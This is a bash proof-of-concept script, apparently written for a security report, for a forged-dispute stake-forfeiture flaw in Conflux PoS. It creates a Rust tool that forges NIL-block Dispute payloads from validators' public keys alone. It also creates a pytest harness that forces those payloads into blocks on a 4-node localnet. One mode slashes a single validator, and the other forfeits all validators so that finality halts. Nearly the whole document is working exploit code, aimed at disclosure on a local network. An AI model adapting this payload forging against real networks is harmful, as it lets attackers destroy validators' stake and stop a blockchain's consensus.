#!/usr/bin/env bash
# ============================================================================
# poc.sh — Conflux PoS Forged-Dispute Stake Forfeiture (Finding 1)
# 4-node localnet confirmation. Harness RACE7.
#
# EVIDENCE FROM RACE6:
#   Phase 1 PASSED: dispute committed (attempt 24, OK=1104 ERR=0), only the
#   targeted validator changed, victim excluded from the next-term committee.
#   Phase 2 FAILED for two harness reasons, not protocol reasons:
#     (a) after the first forfeit the committee shrank 4->3, power 300->215,
#         quorum 201->144; only node1+node3 (72+72) can still reach quorum.
#     (b) the block tree froze at round 5 while the pacemaker kept advancing
#         via timeouts; the sweep window was anchored to the stale tree, so
#         all 3344 proposals targeted rounds the network had already left.
#
# RACE7 DESIGN:
#   * never chain the halt demo onto a degraded committee
#   * two independent modes, each on a fresh healthy 4-node network
#       POC_MODE=single (default) -> one victim, clean attribution (report proof)
#       POC_MODE=halt             -> ONE block carrying all four disputes
#   * sweep anchored to max(tree height, highest chosen round ever observed)
#   * progressive window widening; force-vote deduped per (node, block hash)
#   * voting is NEVER stopped (stop_voting lives in safety-rules and freezes
#     the pacemaker: choose_proposal_to_vote None, round stuck, committed 0)
# ============================================================================
set -euo pipefail
ROOT_DIR="$(cd "$(dirname "${BASH_SOURCE[0]}")" && pwd)"
cd "$ROOT_DIR"; export ROOT_DIR
export POC_MODE="${POC_MODE:-single}"
OUT="$ROOT_DIR/poc-output"; mkdir -p "$OUT"

echo "=================================================================="
echo " Conflux PoS — FORGED-DISPUTE STAKE FORFEITURE (Finding 1)"
echo " harness RACE7   mode=$POC_MODE"
echo "=================================================================="

echo "[1/6] Toolchain..."
command -v cargo >/dev/null || { echo "ERROR: cargo missing (https://rustup.rs)"; exit 1; }
echo "    $(cargo --version)"

echo "[2/6] Building conflux + pos-genesis-tool..."
export CARGO_TARGET_DIR="$ROOT_DIR/build"
cargo build --release --bin conflux --bin pos-genesis-tool 2>&1 | tail -3
rm -rf "$ROOT_DIR/target"; ln -s "$ROOT_DIR/build" "$ROOT_DIR/target"
test -x "$ROOT_DIR/target/release/pos-genesis-tool" || { echo "ERROR: pos-genesis-tool missing"; exit 1; }

echo "[3/6] Python environment..."
if [ ! -d .venv ]; then
  command -v uv >/dev/null || { echo "ERROR: install uv (https://docs.astral.sh/uv/)"; exit 1; }
  uv venv --python 3.11
fi
# shellcheck disable=SC1091
source .venv/bin/activate
echo "    $(python --version)"
if [ -f dev-support/requirements.txt ]; then
  if command -v uv >/dev/null; then
    uv pip sync dev-support/requirements.txt 2>/dev/null || uv pip install -r dev-support/requirements.txt
  else
    pip install -r dev-support/requirements.txt
  fi
fi

echo "[4/6] Rust helper (JSON address + payload)..."
mkdir -p "$ROOT_DIR/tools/dispute_payload_gen/src"
cat > "$ROOT_DIR/tools/dispute_payload_gen/Cargo.toml" <<'CARGO_EOF'
[package]
name = "dispute_payload_gen"
version = "0.1.0"
edition = "2021"

[dependencies]
consensus-types = { path = "../../crates/pos/consensus/consensus-types" }
diem-crypto = { path = "../../crates/pos/crypto/crypto" }
diem-types = { path = "../../crates/pos/types/types" }
serde_json = "1.0"
bcs = "0.1"
CARGO_EOF

cat > "$ROOT_DIR/tools/dispute_payload_gen/src/main.rs" <<'RUST_EOF'
//! Forged NIL-block Dispute payload (JSON) + the victim's 32-byte PoS address.
//! Two NIL blocks, same epoch/round, DIFFERENT round-0 QC payloads.
//! Round-0 QCs verify no signatures; no victim key material is used.
use consensus_types::{block::Block, quorum_cert::QuorumCert, vote_data::VoteData};
use diem_crypto::{hash::{CryptoHash, HashValue}, ValidCryptoMaterialStringExt};
use diem_types::{
    block_info::BlockInfo,
    ledger_info::{LedgerInfo, LedgerInfoWithSignatures},
    term_state::NodeID,
    transaction::{ConflictSignature, DisputePayload, TransactionPayload},
    validator_config::{ConsensusPublicKey, ConsensusVRFPublicKey},
};
use std::collections::BTreeMap;

fn round0_qc(epoch: u64, tag: u8) -> QuorumCert {
    let bi = BlockInfo::new(epoch, 0, HashValue::new([tag; 32]), HashValue::zero(), 0, 0, None, None);
    let vd = VoteData::new(bi.clone(), bi.clone());
    let li = LedgerInfo::new(bi, vd.hash());
    QuorumCert::new(vd, LedgerInfoWithSignatures::new(li, BTreeMap::new()))
}

fn main() {
    let a: Vec<String> = std::env::args().collect();
    if a.len() != 5 { eprintln!("Usage: {} <bls> <vrf> <epoch> <round>", a[0]); std::process::exit(1); }
    let bls = ConsensusPublicKey::from_encoded_string(a[1].trim_start_matches("0x")).expect("bls");
    let vrf = ConsensusVRFPublicKey::from_encoded_string(a[2].trim_start_matches("0x")).expect("vrf");
    let epoch: u64 = a[3].parse().expect("epoch");
    let round: u64 = a[4].parse().expect("round");
    let addr = NodeID::new(bls.clone(), vrf.clone()).addr;
    let na = Block::new_nil(round, round0_qc(epoch, 0x11));
    let nb = Block::new_nil(round, round0_qc(epoch, 0x22));
    let payload = TransactionPayload::Dispute(DisputePayload {
        address: addr, bls_pub_key: bls, vrf_pub_key: vrf,
        conflicting_votes: ConflictSignature::Proposal((
            bcs::to_bytes(&na).unwrap(), bcs::to_bytes(&nb).unwrap())),
    });
    let mut h = String::from("0x");
    for b in addr.as_ref() { h.push_str(&format!("{:02x}", b)); }
    println!("{}", serde_json::json!({ "address": h, "payload": payload }));
}
RUST_EOF
( cd "$ROOT_DIR/tools/dispute_payload_gen" && cargo build --release 2>&1 | tail -3 )

echo "[5/6] Python test (RACE7)..."
cat > "$ROOT_DIR/integration_tests/tests/test_dispute_forfeit_poc.py" <<'PY'
"""
LOCALNET CONFIRMATION — Finding 1: forged-dispute stake forfeiture.

SCOPE
  Authorization gates (mempool admission: validate_dispute_simple +
  verify_signature; proposal packing: verify_dispute + validate_dispute;
  execution: forfeit_node) are proven by the in-process Rust PoC, which also
  carries the CIP-173 negative control. THIS run proves the same payload lands
  and commits in a real 4-node network. Delivery uses test_posForcePropose,
  which substitutes the SUBMISSION CHANNEL only.

MODES
  single : one victim. Asserts clean attribution (only the victim changed) and
           that the victim is excluded from the next-term committee.
  halt   : ONE forced block carrying all four disputes. The current epoch's
           verifier is cached, so the block still commits; the next term elects
           an empty committee and the epoch must STOP advancing.
"""
import os, json, subprocess, time, datetime, pytest
from integration_tests.test_framework.framework_templates import DefaultPoSFramework
from integration_tests.test_framework.util import wait_until, connect_sample_nodes, sync_blocks
from integration_tests.test_framework.mininode import start_p2p_connection

MODE = os.environ.get("POC_MODE", "single").lower()
HARNESS = f"RACE7 mode={MODE}"


class PoC(DefaultPoSFramework):
    def set_test_params(self):
        super().set_test_params()      # 4 nodes, default config => CIP-173 inert

    def setup_network(self):
        self.setup_nodes()
        connect_sample_nodes(self.nodes, self.log)
        sync_blocks(self.nodes)
        start_p2p_connection(self.nodes)


@pytest.fixture(scope="module")
def framework_class():
    return PoC


def gen(bls, vrf, epoch, rnd):
    root = os.environ["ROOT_DIR"]
    tool = next((c for c in (
        os.path.join(root, "build", "release", "dispute_payload_gen"),
        os.path.join(root, "tools", "dispute_payload_gen", "target", "release", "dispute_payload_gen"),
    ) if os.path.exists(c)), None)
    assert tool, "dispute_payload_gen binary not found"
    out = subprocess.run([tool, bls, vrf, str(epoch), str(rnd)],
                         capture_output=True, text=True, check=True)
    return json.loads(out.stdout.strip())


def test_dispute_forfeit_poc(network):
    client, nodes = network.client, network.nodes
    node0 = nodes[0]

    def banner(s):
        print("\n" + "=" * 78 + f"\n{s}\n" + "=" * 78, flush=True)

    banner(f"FINDING 1 — 4-node localnet confirmation\nharness: {HARNESS}")
    print("SCOPE: gates proven in-process (with CIP-173 control); this run proves")
    print("       live landing/commit. Delivery = test hook (channel only).", flush=True)

    client.generate_empty_blocks(60)
    wait_until(lambda: int(client.pos_status()["epoch"], 0) >= 2, timeout=180)

    raw = json.load(open(os.path.join(network.options.tmpdir, "initial_nodes.json")))
    infos = raw["initial_nodes"] if isinstance(raw, dict) else raw
    epoch = int(client.pos_status()["epoch"], 0)
    victims = []
    for i, v in enumerate(infos):
        g = gen(v["bls_key"], v["vrf_key"], epoch, 2)
        victims.append({"i": i, "addr": g["address"], "payload": g["payload"]})
    print(f"\nregistered validators: {len(victims)}   payload epoch: {epoch}", flush=True)

    def acct(a): return client.pos_get_account(a)["status"]
    def avail(a): return int(acct(a)["availableVotes"], 0)
    def snapshot(): return {v["addr"]: acct(v["addr"]) for v in victims}

    def show(tag, snap):
        print(f"\n{tag}")
        for v in victims:
            s = snap[v["addr"]]
            print(f"    node{v['i']} {v['addr'][:18]}.. "
                  f"available={int(s['availableVotes'],0):<6} locked={int(s['locked'],0):<6} "
                  f"unlocked={int(s['unlocked'],0):<6} forfeited={int(s['forfeited'],0)}")

    def committee():
        try:
            return node0.pos_getCommittee()["currentCommittee"]
        except Exception as e:
            print(f"    (committee query failed: {e})")
            return None

    def chosen(n):
        try:
            return n.test_posGetChosenProposal()
        except Exception:
            return None

    banner("BEFORE EXPLOIT — all four validators")
    before = snapshot(); show("accounts:", before)
    cb = committee()
    print(f"\ncommittee members={len(cb['nodes'])} "
          f"total_power={int(cb['totalVotingPower'],0)} "
          f"quorum={int(cb.get('quorumVotingPower','0x0'),0)}")
    assert all(avail(v["addr"]) > 0 for v in victims)

    # ---------------- instrumented, drift-aware injection ----------------
    shots, voted = {}, set()
    max_seen = 0

    def sweep(payloads, done, max_attempts=80):
        nonlocal max_seen
        ok = err = 0
        samples = []
        window = 12
        for attempt in range(max_attempts):
            blocks = client.pos_get_consensus_blocks()
            by_round = {}
            if isinstance(blocks, list):
                for x in blocks:
                    if isinstance(x, dict) and "hash" in x and "round" in x:
                        by_round[int(x["round"], 16)] = x["hash"]
            live = {}
            for n in nodes:
                c = chosen(n)
                if isinstance(c, dict) and "hash" in c and "round" in c:
                    r = int(c["round"], 16)
                    by_round.setdefault(r, c["hash"])
                    live[c["hash"]] = r
                    max_seen = max(max_seen, r)
            if not by_round:
                pytest.fail(f"cannot derive any parent block; raw={blocks}")

            h = max(by_round)
            parent = by_round[h]                 # highest certified block
            lo = max(h, max_seen)                # follow the pacemaker, not just the tree
            if attempt and attempt % 20 == 0:
                window = min(window + 12, 60)    # widen if the network drifted away
            targets = list(range(lo + 1, lo + 1 + window))

            if attempt == 0:
                print(f"  tree rounds={sorted(by_round)} parent={parent[:16]}.. "
                      f"window={window} txs/block={len(payloads)}", flush=True)

            for r in targets:
                for n in nodes:
                    try:
                        n.test_posForcePropose(hex(r), parent, payloads)
                        ok += 1
                        shots[(n.index, r)] = shots.get((n.index, r), 0) + 1
                    except Exception as e:
                        err += 1
                        if len(samples) < 5:
                            samples.append(f"node{n.index} r={r}: {type(e).__name__}: {e}")

            # help QC formation; never ask a node to vote twice for the same hash
            if live:
                bh = max(live, key=lambda k: live[k])
                for n in nodes:
                    key = (n.index, bh)
                    if key in voted:
                        continue
                    try:
                        n.test_posForceVoteProposal(bh)
                        voted.add(key)
                    except Exception:
                        pass

            client.generate_empty_blocks(2)
            if done():
                return True, ok, err, samples, attempt + 1
            if (attempt + 1) % 10 == 0:
                print(f"    attempt {attempt+1}/{max_attempts} ok={ok} err={err} "
                      f"tree_h={h} max_seen={max_seen} window={window}", flush=True)
            time.sleep(0.15)
        return False, ok, err, samples, max_attempts

    def report(ok, err, samples, att):
        print(f"\nforce_propose OK={ok} ERR={err}  attempts={att}")
        for s in samples:
            print(f"  ERR: {s}")
        print(f"  distinct (node,round) pairs={len(shots)}; "
              f"rounds covered={sorted({r for _n, r in shots})}")
        print("  NOTE: retries may differ by timestamp — a proposer-side artifact of")
        print("        the debug hook. The victim signs nothing; evidence is fabricated.")

    def wait_next_epoch(limit=300):
        ep0 = int(client.pos_status()["epoch"], 0)
        print(f"  epoch={ep0}; terms advance by PoS ROUNDS, not PoW blocks. Polling...", flush=True)
        deadline = time.time() + limit
        while time.time() < deadline:
            client.generate_empty_blocks(20); time.sleep(2)
            ep = int(client.pos_status()["epoch"], 0)
            if ep > ep0:
                print(f"  epoch advanced {ep0} -> {ep}", flush=True)
                return True, ep
        return False, ep0

    # ------------------------------- MODE: single -------------------------------
    if MODE == "single":
        v0 = victims[0]
        banner("ATTACK — forged dispute against ONE validator (public keys only)")
        print(f"  victim = node{v0['i']} {v0['addr']}")
        print(f"  attack start UTC: {datetime.datetime.utcnow().isoformat()}", flush=True)
        landed, ok, err, samples, att = sweep([v0["payload"]], lambda: avail(v0["addr"]) == 0)
        report(ok, err, samples, att)
        assert landed, "dispute never committed — read OK/ERR and rounds covered above"
        print(f"  dispute COMMITTED at attempt {att}", flush=True)

        banner("AFTER — clean attribution check")
        after = snapshot(); show("accounts:", after)
        print("\nNOTE: forfeited() is still 0 here; it grows only at withdrawal")
        print("      maturity. The forfeit shows as availableVotes=0 plus")
        print("      exempt_from_forfeit being set (in-process PoC STEP 4).", flush=True)
        assert avail(v0["addr"]) == 0
        for v in victims[1:]:
            assert int(after[v["addr"]]["availableVotes"], 0) == \
                   int(before[v["addr"]]["availableVotes"], 0), \
                   f"collateral change on node{v['i']} — attribution not clean"
        print("\nattribution: ONLY the targeted validator changed. Clean.", flush=True)

        banner("IMPACT — victim excluded from the next-term committee")
        advanced, _ = wait_next_epoch()
        assert advanced, "PoS term did not advance within 300s"
        time.sleep(3)
        ca = committee(); assert ca is not None
        print(f"  committee members={len(ca['nodes'])} total_power={int(ca['totalVotingPower'],0)}")
        for nd in ca["nodes"]:
            print(f"    {json.dumps(nd)}")
        present = v0["addr"].replace("0x", "").lower() in json.dumps(ca).lower()
        print(f"\nvictim present in committee: {present}")
        print("  (total_power is context only; committee size varies between terms")
        print("   for unrelated reasons, so it is NOT the attribution assertion.)", flush=True)
        assert not present, "victim re-elected despite forfeit"

        banner("RESULT")
        print("  Forged NIL-block dispute committed on a live 4-node network.")
        print("  Only the targeted validator changed; it is excluded from the next term.")
        print("  Boundary: the PoS unlock signal is suppressed. Effects on funds held")
        print("            by the PoW staking contract are out of scope here.\n", flush=True)
        return

    # -------------------------------- MODE: halt --------------------------------
    banner("ATTACK — ONE block carrying all four forged Dispute transactions")
    print("  The current epoch's verifier is cached, so the block still commits.")
    print("  The submitting proposer is among the targets here because there is no")
    print("  non-validator PoS submission RPC. verify_dispute/validate_dispute never")
    print("  read the sender; the in-process PoC proves an independent 1-vote attacker.")
    print(f"  attack start UTC: {datetime.datetime.utcnow().isoformat()}", flush=True)
    landed, ok, err, samples, att = sweep(
        [v["payload"] for v in victims],
        lambda: all(avail(v["addr"]) == 0 for v in victims))
    report(ok, err, samples, att)
    assert landed, "batch dispute never committed — read OK/ERR and rounds covered above"
    print(f"  batch dispute COMMITTED at attempt {att}", flush=True)

    banner("AFTER — all validators forfeited")
    after = snapshot(); show("accounts:", after)
    assert all(avail(v["addr"]) == 0 for v in victims)

    banner("IMPACT — next term elects an empty committee, then the epoch must STOP")
    advanced, epB = wait_next_epoch(limit=240)
    time.sleep(3)
    ca = committee()
    n2 = len(ca["nodes"]) if ca else -1
    p2 = int(ca["totalVotingPower"], 0) if ca else -1
    print(f"  boundary reached={advanced}  committee members={n2} total_power={p2}")
    if ca:
        for nd in ca["nodes"]:
            print(f"    {json.dumps(nd)}")

    st1 = client.pos_status()
    h1 = int(st1["latestCommitted"], 0)
    print("\n  halt watch: no committee -> no proposer, no quorum. Watching 60s...", flush=True)
    t_end = time.time() + 60
    while time.time() < t_end:
        client.generate_empty_blocks(10); time.sleep(3)
    st2 = client.pos_status()
    epC, h2 = int(st2["epoch"], 0), int(st2["latestCommitted"], 0)
    halted = (epC == epB and h2 == h1)
    print(f"  epoch {epB} -> {epC}   committed {h1} -> {h2}   halted={halted}", flush=True)
    assert (n2 == 0 or p2 == 0) and halted, \
        f"expected empty committee AND no progress (members={n2} power={p2} halted={halted})"

    banner("RESULT")
    print("  All four validators forfeited by fabricated NIL-block evidence.")
    print("  Next-term committee is empty and PoS finality STOPPED on a live network.")
    print("  Boundary: the PoS unlock signal is suppressed. Effects on funds held")
    print("            by the PoW staking contract are out of scope here.\n", flush=True)
PY

if grep -q "Stopping honest proposing" "$ROOT_DIR/integration_tests/tests/test_dispute_forfeit_poc.py"; then
  echo "ERROR: old harness detected"; exit 1
fi
echo "    Test created"

echo "[6/6] Running (mode=$POC_MODE)..."
set +e
pytest -v -s "$ROOT_DIR/integration_tests/tests/test_dispute_forfeit_poc.py" \
  --tb=short --conflux-nocleanup 2>&1 | tee "$OUT/localnet-$POC_MODE.txt"
RC=${PIPESTATUS[0]}
set -e
echo ""; echo "exit=$RC   log: $OUT/localnet-$POC_MODE.txt"
exit "$RC"
